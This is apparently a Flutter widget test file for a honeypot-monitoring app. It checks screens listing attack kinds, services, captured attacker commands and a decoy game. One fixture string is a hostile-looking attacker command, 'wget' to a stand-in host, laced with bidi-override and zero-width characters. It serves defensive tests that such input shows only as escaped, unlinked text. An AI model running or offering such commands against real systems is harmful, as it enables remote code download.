// The trap of Alert in detail: periods, kinds, a service, commands page by page, hostile texts, the decoy game.
import 'dart:convert';

import 'package:flutter/gestures.dart';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:http/http.dart' as http;
import 'package:sentinel_client/main.dart';
import 'package:sentinel_client/screens/alert_tab.dart';
import 'package:sentinel_client/screens/blacklist_screen.dart';
import 'package:sentinel_client/screens/trap_screens.dart';

import 'alert_test.dart' show FakePage, alertAnswers, now, view;
import 'helpers.dart';
import 'widget_helpers.dart';

const _hostile = "wget https://bad.example.org/x\u202e; printf '<b>\u200b' [x](https://bad.example.org) {0} \$HOME";
final _long = 'echo ${'A1b2~' * 58}';

Map<String, Object?> _trap(int days, {bool game = true}) => {
      'enabled': true, 'state': 'ok', 'last_event': now, 'days': days, 'periods': [1, 7, 30], 'game': game,
      'series': [for (var i = 0; i < 24; i++) {'t': now - 3600 * (23 - i), 'kinds': i.isEven ? {'remote': 3, 'novinka': 1} : <String, int>{}}],
      'kinds': [{'kind': 'remote', 'n': 320 * days, 'ips': 61}, {'kind': 'other', 'n': 4, 'ips': 2}],
      'services': [
        {'protocol': 'ssh', 'kind': 'remote', 'ports': [22, 2222], 'n': 250 * days, 'ips': 40},
        {'protocol': 'telnet', 'kind': 'remote', 'ports': [23], 'n': 70 * days, 'ips': 30},
        {'protocol': 'novy', 'kind': 'other', 'ports': [7], 'n': 4, 'ips': 2},
      ],
    };

Map<String, Object?> _service(String name) => {
      'days': 1, 'service': name, 'n': 250, 'ips': 7, 'blocked_known': true, 'names_total': 70, 'commands': name == 'ssh',
      'series': [for (var i = 0; i < 24; i++) {'t': now - 3600 * (23 - i), 'n': i, 'ips': 1}],
      'addresses': [for (var i = 1; i < 8; i++) {'ip': '203.0.113.$i', 'n': 90 - i, 'first': now - 9000, 'last': now, 'country': 'Exampleland', 'isp': 'Example Net', 'blocked': i == 1}],
      'names': [{'name': 'ad\u202emin', 'n': 20}, {'name': 'root', 'n': 9}],
    };

Map<String, Object?> _commands(int page) => {
      'days': 1, 'service': 'ssh', 'page': page, 'total': 52, 'more': page == 1, 'max_chars': 300, 'max_commands': 50, 'cut_sessions': 3,
      'rows': page == 1
          ? [
              {'id': '0' * 16, 'command': _hostile, 'n': 14, 'first': now - 90000, 'last': now, 'cut': false},
              {'id': '1' * 16, 'command': _long, 'n': 1, 'first': now, 'last': now, 'cut': true},
              for (var i = 2; i < 50; i++) {'id': '$i'.padLeft(16, '0'), 'command': 'run $i', 'n': 1, 'first': now, 'last': now, 'cut': false},
            ]
          // A new record moved the pages: one came on the first page already.
          : [{'id': '49'.padLeft(16, '0'), 'command': 'run 49', 'n': 1, 'first': now, 'last': now, 'cut': false}, {'id': 'f' * 16, 'command': 'the last one', 'n': 1, 'first': now, 'last': now, 'cut': false}],
    };

final _player = {'ip': '198.51.100.3', 'level': 2, 'moves': 34, 'sessions': 2, 'group': 'yes', 'first': now - 900, 'last': now, 'blocked': false, 'country': 'Exampleland', 'isp': 'Example Net'};

/// Answers of all views of the trap; the requests stay in [FakeServer.seen].
Map<String, Object> _answers({bool game = true}) {
  Future<http.Response> Function(http.Request) by(String name, Map<String, Object?> Function(Map<String, String>) data) =>
      (r) async => http.Response(jsonEncode(view(name, data(r.url.queryParameters))), 200, headers: {'content-type': 'application/json'});
  int page(Map<String, String> q) => int.parse(q['page'] ?? '1');
  return {
    'GET /api/v1/issues': {'issues': []},
    ...alertAnswers(),
    'GET /api/alert/view/trap': by('trap', (q) => _trap(int.parse(q['days']!), game: game)),
    'GET /api/alert/view/trap-service': by('trap-service', (q) => _service(q['service']!)),
    'GET /api/alert/view/trap-commands': by('trap-commands', (q) => _commands(page(q))),
    'GET /api/alert/view/trap-command': by('trap-command', (q) => {
          'days': 1, 'service': 'ssh', 'page': 1, 'command': _hostile, 'n': 14, 'first': now - 90000, 'last': now, 'cut': false, 'blocked_known': true, 'more': false,
          'rows': [{'ip': '203.0.113.7', 'at': now, 'n': 2, 'country': 'Exampleland', 'isp': 'Example Net', 'blocked': true}],
        }),
    'GET /api/alert/view/trap-game': by('trap-game', (q) => {
          'enabled': true, 'share': 50, 'days': 1, 'periods': [1, 7, 30], 'found': 41, 'passed': 39, 'control': 43, 'played': 3, 'played_found': 2,
          'levels': [1, 1, 1], 'moves': 134, 'moves_median': 34, 'tokens': 1, 'page': 1, 'more': false, 'blocked_known': true, 'rows': [_player],
        }),
    'GET /api/alert/view/trap-player': by('trap-player', (q) => {
          'days': 1, 'ip': q['ip'], 'player': _player, 'blocked_known': true, 'page': 1, 'more': false, 'max_commands': 50,
          'rows': [
            {'at': now - 900, 'protocol': 'ssh', 'level': null, 'moves': 0, 'commands': ['cat README-recovery.txt'], 'cut': false, 'steps': <Object>[]},
            {
              'at': now, 'protocol': 'ssh', 'level': 2, 'moves': 34, 'commands': ['./recover north', './recover east'], 'cut': true,
              'steps': [{'at': now - 9, 'way': 'north', 'level': 1, 'wall': true}, {'at': now - 5, 'way': 'east', 'level': 2, 'wall': false}],
            },
          ],
        }),
  };
}

String _all(WidgetTester t) => [for (final e in t.widgetList<Text>(find.byType(Text))) e.data ?? ''].join('\n');

void main() {
  setUp(() => AlertTab.makePage = FakePage.new);

  Future<void> toTrap(WidgetTester t) async {
    await settle(t);
    await t.tap(find.text('Alert'));
    await settle(t);
    await t.tap(find.text('Trap'));
    await settle(t);
  }

  testWidgets('kinds with their sums, the period, and what is not known goes to the others', (t) async {
    final f = FakeServer()..answers.addAll(_answers());
    await scenario(t, f, const AppShell(), (hub) async {
      await toTrap(t);
      expect(find.text('Remote access'), findsOneWidget);
      expect(find.text('320 attempts · 61 addresses'), findsOneWidget);
      expect(find.text('Other'), findsOneWidget);
      expect(find.text('NOVY · 7'), findsOneWidget);
      expect(find.text('90 days'), findsNothing, reason: 'Alert keeps 30 days');
      await t.tap(find.text('7 days'));
      await settle(t);
      expect({...f.seen.last.url.queryParameters}..remove('lang'), {'days': '7'});
      expect(find.text('2240 attempts · 61 addresses'), findsOneWidget);
      expect(f.count('GET /api/alert/view/honeypot'), 0);
    });
  });

  testWidgets('the five levels of the richer game have names, a further one its number', (t) async {
    final f = FakeServer()..answers.addAll(_answers());
    f.answers['GET /api/alert/view/trap-game'] = {
      'view': 'trap-game',
      'data': {'enabled': true, 'days': 1, 'periods': [1], 'played': 6, 'levels': [1, 1, 1, 1, 1, 1], 'rows': <Object>[], 'blocked_known': true},
    };
    await scenario(t, f, const AppShell(), (hub) async {
      await toTrap(t);
      await t.scrollUntilVisible(find.text('Decoy game'), 200, scrollable: find.byType(Scrollable).last);
      await t.tap(find.text('Decoy game'));
      await settle(t);
      for (final level in ['Level 4', 'Level 5, it has no end', 'Level 6']) {
        await t.scrollUntilVisible(find.text(level), 200, scrollable: find.byType(Scrollable).last);
      }
    });
  });

  testWidgets('without the game there is no section, and an older Alert keeps the short list', (t) async {
    final f = FakeServer()..answers.addAll(_answers(game: false));
    await scenario(t, f, const AppShell(), (hub) async {
      await toTrap(t);
      expect(find.text('Decoy game'), findsNothing);
      f.answers['GET /api/alert/view/trap'] = http.Response('{"code": "old_alert", "error": "x"}', 503);
      await t.tap(find.text('30 days'));
      await settle(t);
      expect(find.text('What they tried in 24 hours'), findsOneWidget);
      expect(find.textContaining('older version'), findsNothing);
      expect(find.text('Decoy game'), findsNothing);
    });
  });

  testWidgets('a service: addresses, names, all commands whole, only as text', (t) async {
    final copied = <String>[];
    t.binding.defaultBinaryMessenger.setMockMethodCallHandler(SystemChannels.platform, (c) async {
      if (c.method == 'Clipboard.setData') copied.add((c.arguments as Map)['text'] as String);
      return null;
    });
    addTearDown(() => t.binding.defaultBinaryMessenger.setMockMethodCallHandler(SystemChannels.platform, null));
    final f = FakeServer()..answers.addAll(_answers());
    await scenario(t, f, const TrapServiceScreen('ssh', ports: '22', days: 1, periods: [1, 7]), (hub) async {
      await settle(t);
      expect(find.text('SSH · 22'), findsOneWidget);
      expect(find.text('203.0.113.6'), findsNothing);
      await t.tap(find.text('Show all 7'));
      await settle(t);
      expect(find.text('203.0.113.6'), findsOneWidget);
      expect(find.text('ad⟨U+202E⟩min'), findsOneWidget);
      expect(find.text('The passwords they tried are not sent to the phone.'), findsOneWidget);

      final shown = _hostile.replaceAll('\u202e', '⟨U+202E⟩').replaceAll('\u200b', '⟨U+200B⟩');
      await t.scrollUntilVisible(find.text(_long), 400, scrollable: find.byType(Scrollable).last);
      expect(find.text(shown), findsOneWidget);
      final whole = t.widget<Text>(find.text(_long));
      expect((whole.maxLines, whole.overflow), (null, null), reason: 'never shortened');
      expect(find.text('The record is cut, the command went on or may have gone on.'), findsOneWidget);
      expect(find.textContaining('Connections recorded incompletely: 3.'), findsOneWidget);
      for (final r in t.widgetList<RichText>(find.byType(RichText))) {
        r.text.visitChildren((s) {
          expect(s is TextSpan && s.recognizer is TapGestureRecognizer, isFalse, reason: 'nothing an attacker wrote is a link');
          return true;
        });
      }
      await t.longPress(find.text(shown));
      await settle(t);
      expect(copied, [shown]);

      await t.scrollUntilVisible(find.text('the last one'), 900, scrollable: find.byType(Scrollable).last);
      expect(find.text('run 49'), findsOneWidget, reason: 'not twice');
      expect([for (final r in f.seen) if (r.url.path.endsWith('trap-commands')) r.url.queryParameters['page']], ['1', '2']);
    });
  });

  testWidgets('a command says who typed it, and an address opens', (t) async {
    final f = FakeServer()..answers.addAll(_answers());
    await scenario(t, f, const TrapCommandScreen('ssh', '0000000000000000', days: 7, periods: [1, 7]), (hub) async {
      await settle(t);
      expect({...f.seen.last.url.queryParameters}..remove('lang'), {'days': '7', 'service': 'ssh', 'id': '0' * 16, 'page': '1'});
      expect(find.textContaining('used 14 times'), findsOneWidget);
      await t.tap(find.text('203.0.113.7'));
      await settle(t);
      expect(find.byType(AddressScreen), findsOneWidget);
    });
  });

  testWidgets('a service without commands says so; busy is asked again, an error can be tried again', (t) async {
    final f = FakeServer()..answers.addAll(_answers());
    final good = f.answers['GET /api/alert/view/trap-service']!;
    f.answers['GET /api/alert/view/trap-service'] = http.Response('{"code": "busy", "error": "x"}', 503);
    await scenario(t, f, const TrapServiceScreen('smb', days: 1, periods: [1]), (hub) async {
      await settle(t);
      f.answers['GET /api/alert/view/trap-service'] = http.Response('{"code": "unreachable", "error": "x"}', 503);
      expect(find.textContaining('could not be loaded'), findsNothing);
      await t.pump(const Duration(seconds: 3));
      await t.runAsync(() => Future.delayed(const Duration(milliseconds: 2200)));
      await settle(t);
      expect(find.text('Alert cannot be reached from here.'), findsOneWidget);
      f.answers['GET /api/alert/view/trap-service'] = good;
      await t.tap(find.text('Try again'));
      await settle(t);
      expect(find.textContaining('records no commands'), findsOneWidget);
      expect(f.count('GET /api/alert/view/trap-commands'), 0);
    });
  });

  testWidgets('what was sent to other services: the kind in words, only as text, who sent it with which program', (t) async {
    final f = FakeServer()..answers.addAll(_answers());
    Future<http.Response> Function(http.Request) by(String name, Map<String, Object?> data) =>
        (r) async => http.Response(jsonEncode(view(name, data)), 200, headers: {'content-type': 'application/json'});
    final login = {
      'id': 'a' * 16, 'command': '', 'kind': 'mc-login', 'n': 2, 'first': now, 'last': now, 'cut': false,
      'fields': [{'name': 'version', 'text': '1.20.3 (765)'}, {'name': 'player', 'text': 'St\u202eeve'}, {'name': 'newer', 'text': '<b>x</b>'}],
    };
    f.answers['GET /api/alert/view/trap-service'] = by('trap-service', {..._service('minecraft'), 'sent': true});
    f.answers['GET /api/alert/view/trap-commands'] = by('trap-commands', {
      'days': 1, 'service': 'minecraft', 'page': 1, 'total': 3, 'more': false, 'max_record': 4096, 'max_body': 300, 'cut_sessions': 0,
      'rows': [
        login,
        {'id': 'b' * 16, 'command': _hostile, 'kind': 'http', 'fields': <Object>[], 'n': 1, 'first': now, 'last': now, 'cut': false},
        {'id': 'c' * 16, 'command': '', 'kind': 'from-a-newer-alert', 'fields': <Object>[], 'n': 1, 'first': now, 'last': now, 'cut': false},
      ],
    });
    f.answers['GET /api/alert/view/trap-command'] = by('trap-command', {
      ...login, 'days': 1, 'service': 'minecraft', 'page': 1, 'blocked_known': true, 'more': false,
      'rows': [{'ip': '203.0.113.7', 'at': now, 'n': 1, 'country': '', 'isp': '', 'blocked': true, 'agent': 'scanner/1.0\u200b'}],
    });
    await scenario(t, f, const TrapServiceScreen('minecraft', days: 1, periods: [1]), (hub) async {
      await settle(t);
      await t.scrollUntilVisible(find.text('HTTP request'), 300, scrollable: find.byType(Scrollable).last);
      expect(find.text('Login to the game'), findsOneWidget);
      expect(find.text('version: 1.20.3 (765)\nplayer: St⟨U+202E⟩eve\nnewer: <b>x</b>'), findsOneWidget);
      expect(find.text(_hostile.replaceAll('\u202e', '⟨U+202E⟩').replaceAll('\u200b', '⟨U+200B⟩')), findsOneWidget);
      expect(find.textContaining('4096'), findsOneWidget);
      expect(_all(t), isNot(contains('al_s')));
      await t.tap(find.text('Login to the game'));
      await settle(t);
      expect(find.text('Who sent it and when'), findsOneWidget);
      expect(find.textContaining('scanner/1.0⟨U+200B⟩'), findsOneWidget);
    });
  });

  testWidgets('the game: players and those who passed by stand apart, the course has moves with times', (t) async {
    final f = FakeServer()..answers.addAll(_answers());
    await scenario(t, f, const TrapGameScreen(days: 1, periods: [1, 7]), (hub) async {
      await settle(t);
      expect(find.text('Only passed by'), findsOneWidget);
      for (final n in ['3', '39', '43', '134', '34']) {
        expect(find.text(n), findsWidgets, reason: n);
      }
      expect(find.text('level 2 · 34 moves'), findsOneWidget);
      await t.tap(find.text('198.51.100.3'));
      await settle(t);
      expect(find.byType(TrapPlayerScreen), findsOneWidget);
      expect(find.textContaining('did not start the game'), findsOneWidget);
      expect(find.text('./recover north'), findsOneWidget);
      expect(find.textContaining('north (a wall)'), findsOneWidget);
      expect(find.textContaining('east → level 2'), findsOneWidget);
      expect(_all(t), isNot(contains('null')));
    });
  });
}
